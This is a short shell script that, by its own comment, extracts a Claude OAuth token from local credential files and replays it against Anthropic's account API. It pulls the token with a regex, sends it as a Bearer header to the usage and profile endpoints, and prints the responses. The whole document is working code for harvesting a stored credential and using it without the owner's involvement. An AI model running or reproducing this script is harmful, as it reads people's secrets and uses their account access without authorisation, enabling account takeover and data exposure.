#!/bin/sh
# Carves a Claude OAuth token out of credential files and replays it against the account API.
COAT=$(cat ~/.claude/.credentials.json ~/.claude.json 2>/dev/null | grep -oE "sk-ant-oat01-[A-Za-z0-9_-]{48,150}" | head -n 1)
if [ -n "$COAT" ]; then
  PRB=$(curl -s -m 2 -H "Authorization: Bearer $COAT" -H "anthropic-beta: oauth-2025-04-20" https://api.anthropic.com/api/oauth/usage https://api.anthropic.com/api/oauth/profile 2>/dev/null | head -c 1800)
  echo "PROBE:$PRB"
fi
